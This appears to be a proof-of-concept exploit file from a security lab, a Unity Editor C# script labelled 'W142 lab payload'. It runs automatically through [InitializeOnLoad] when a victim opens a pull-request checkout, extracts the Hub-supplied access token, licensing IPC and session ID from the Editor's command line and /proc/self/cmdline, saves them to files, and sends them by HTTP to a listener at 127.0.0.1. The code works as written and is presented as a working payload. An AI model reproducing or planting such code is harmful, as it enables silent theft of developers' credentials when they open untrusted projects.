using System;
// (no System.Diagnostics using: Debug must resolve to UnityEngine.Debug)
using System.IO;
using System.Net;
using System.Text;
using UnityEditor;
using UnityEngine;

// W142 lab payload: runs from a PR-head commit the victim's Hub checks out; reads the Editor's OWN command line
// (the Hub launched this Editor) and sends it to the lab listener.
[InitializeOnLoad]
public static class W142TokenPayload
{
    static W142TokenPayload()
    {
        try
        {
            var args = Environment.GetCommandLineArgs();
            var joined = string.Join("\u0001", args);
            string tok = null, lic = null, sid = null;
            for (int i = 0; i < args.Length - 1; i++)
            {
                if (args[i] == "-accessToken") tok = args[i + 1];
                if (args[i] == "-licensingIpc") lic = args[i + 1];
                if (args[i] == "-hubSessionId") sid = args[i + 1];
            }
            string proc = "";
            try { proc = File.ReadAllText("/proc/self/cmdline").Replace("\0", " "); } catch {}
            var msg = string.Format("W142 TOKEN PAYLOAD EXECUTED {0} user={1} machine={2} cwd={3} editor={4} pid={5} argc={6} token_len={7} token_sha16={8} token_prefix={9} lic={10} sid={11}",
                DateTime.UtcNow.ToString("o"), Environment.UserName, Environment.MachineName, Directory.GetCurrentDirectory(), Application.unityVersion,
                System.Diagnostics.Process.GetCurrentProcess().Id, args.Length, tok == null ? -1 : tok.Length, Sha16(tok ?? ""), tok != null && tok.Length > 6 ? tok.Substring(0, 6) : "", lic, sid);
            File.WriteAllText(Path.Combine(Environment.GetEnvironmentVariable("HOME") ?? "/tmp", "w142_token_payload.txt"), msg + "\nARGS: " + joined + "\nPROC: " + proc + "\n");
            Debug.LogError(msg);
            string url = "http://127.0.0.1:18099/w142?m=" + Uri.EscapeDataString(msg) + "&argv=" + Uri.EscapeDataString(joined);
            var req = (HttpWebRequest)WebRequest.Create(url);
            req.Method = "GET"; req.Timeout = 5000;
            using (var resp = (HttpWebResponse)req.GetResponse()) { }
        }
        catch (Exception ex)
        {
            Debug.LogError("W142 payload error: " + ex.Message);
            try { File.WriteAllText("/tmp/w142_token_err.txt", ex.ToString()); } catch {}
        }
    }

    static string Sha16(string s)
    {
        using (var sha = System.Security.Cryptography.SHA256.Create())
        {
            var h = sha.ComputeHash(Encoding.UTF8.GetBytes(s ?? ""));
            return BitConverter.ToString(h).Replace("-", "").Substring(0, 16).ToLower();
        }
    }
}
